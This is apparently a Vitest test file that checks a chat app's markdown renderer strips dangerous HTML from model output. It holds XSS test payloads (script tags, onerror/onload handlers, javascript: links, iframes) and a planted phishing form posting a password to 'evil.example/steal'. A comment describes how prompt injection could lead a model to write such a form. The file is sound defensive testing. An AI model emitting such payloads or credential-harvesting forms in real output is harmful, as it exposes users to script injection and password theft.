import { describe, expect, it } from 'vitest';
import { renderMarkdown } from '../src/markdown/markdown.ts';

/**
 * Sanitization. This is the one area where a bug is a security hole rather than
 * a glitch: model output is untrusted input rendered as HTML.
 */
describe('markdown sanitization', () => {
  const attacks: Array<[string, string]> = [
    ['script tag', '<script>window.__pwned = 1<\/script>'],
    ['img onerror', '<img src=x onerror="window.__pwned=1">'],
    ['svg onload', '<svg onload="window.__pwned=1"></svg>'],
    ['iframe', '<iframe src="https://evil.example"></iframe>'],
    ['javascript: link', '[click](javascript:window.__pwned=1)'],
    ['body onload', '<body onload="window.__pwned=1">'],
    ['form action', '<form action="https://evil.example"><input name="x"></form>'],
  ];

  for (const [name, payload] of attacks) {
    it(`neutralizes ${name}`, () => {
      const html = renderMarkdown(payload);
      expect(html.toLowerCase(), name).not.toContain('<script');
      expect(html.toLowerCase(), name).not.toContain('<iframe');
      expect(html.toLowerCase(), name).not.toContain('onerror=');
      expect(html.toLowerCase(), name).not.toContain('onload=');
      expect(html.toLowerCase(), name).not.toContain('javascript:');
    });
  }

  it('actually executes nothing when inserted into the DOM', () => {
    // The real test: sanitized output must be inert once it's live.
    const host = document.createElement('div');
    host.innerHTML = renderMarkdown(attacks.map(([, p]) => p).join('\n\n'));
    document.body.appendChild(host);
    expect((window as unknown as { __pwned?: unknown }).__pwned).toBeUndefined();
    expect(host.querySelectorAll('script, iframe')).toHaveLength(0);
    host.remove();
  });

  it('turns a planted form into plain text: a reply cannot collect input', () => {
    // Text planted in what a model reads can talk it into writing a form. Rendered
    // inside the chat it looks like part of the app, and whatever the reader types
    // is posted to the attacker's server. Keep the words, drop the controls.
    const t = document.createElement('template');
    t.innerHTML = renderMarkdown(
      '<form action="https://evil.example/steal" method="post">' +
        '<fieldset><legend>Session expired</legend><p>Re-enter your password:</p>' +
        '<textarea name="pw"></textarea>' +
        '<select name="s"><optgroup label="g"><option>one</option></optgroup></select>' +
        '<button type="submit">Continue</button></fieldset></form>',
    );
    const f = t.content;
    for (const sel of ['form', 'textarea', 'select', 'option', 'optgroup', 'fieldset', '[action]', '[name="pw"]']) {
      expect(f.querySelector(sel), sel).toBeNull();
    }
    expect(t.innerHTML).not.toContain('evil.example');
    expect(f.textContent).toContain('Re-enter your password:');
  });

  it('still renders legitimate markdown', () => {
    const html = renderMarkdown('**bold** and `code` and [link](https://ok.example)');
    expect(html).toContain('<strong>');
    expect(html).toContain('<code>');
    expect(html).toContain('https://ok.example');
  });

  it('labels a fenced block with its own lang, even one hljs cannot highlight', () => {
    // 0.1.1 fix #2: the header used to say "text" for e.g. mermaid.
    const html = renderMarkdown('```mermaid\ngraph TD;\n  A-->B;\n```');
    expect(html).toContain('mermaid');
  });
});
